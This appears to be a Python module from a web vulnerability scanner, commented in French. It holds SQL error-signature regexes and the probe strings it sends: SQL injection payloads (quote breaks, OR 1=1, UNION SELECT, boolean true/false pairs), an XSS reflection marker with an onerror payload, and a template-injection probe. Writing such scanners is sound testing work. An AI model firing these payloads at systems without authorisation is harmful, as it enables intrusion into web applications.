import re

# Signatures d'erreur SGBD : regex precises plutot que des sous-chaines vagues
# (ex: "ora-" ou "syntax error" seuls), pour reduire les faux positifs.
SQL_ERROR_PATTERNS = [
    re.compile(r"sqlite3\.operationalerror", re.I),
    re.compile(r"unrecognized token", re.I),
    re.compile(r"near \".*\": syntax error", re.I),
    re.compile(r"you have an error in your sql syntax", re.I),
    re.compile(r"warning: mysqli?_fetch", re.I),
    re.compile(r"ora-\d{5}", re.I),
    re.compile(r"unterminated quoted string", re.I),
    re.compile(r"unclosed quotation mark after the character string", re.I),
]

ERROR_PAYLOADS = ["'", '"', "' OR '1'='1", "' UNION SELECT NULL--"]

# Paires (vrai, faux) pour le SQLi booleen. Trois variantes, dont une adaptee
# a un contexte LIKE '%...%' (le payload "' AND 1=1--" seul y est souvent
# sans effet observable).
BOOLEAN_PAIRS = [
    ("' OR '1'='1'--", "' OR '1'='2'--"),
    ("' AND 1=1--", "' AND 1=2--"),
    ("%' OR '1'='1", "%' OR '1'='2"),
]

# Marqueur unique par scan pour la detection XSS : on ne confond jamais un
# ancien contenu de page avec le payload qu'on vient d'envoyer. Choisi SANS
# apostrophe : une apostrophe peut casser une requete SQL en amont (contexte
# LIKE) et produire un 500 qui masque la reflexion avant meme qu'on ait pu
# l'observer.
XSS_MARKER = "xsScAn7f3q"
XSS_PROBE = f"{XSS_MARKER}<>\""
XSS_EXEC_PAYLOAD = "\"><img src=x onerror=alert(1)>"

SSTI_PAYLOAD = "{{7*7}}ssti99"
SSTI_SIGNATURE = "49ssti99"
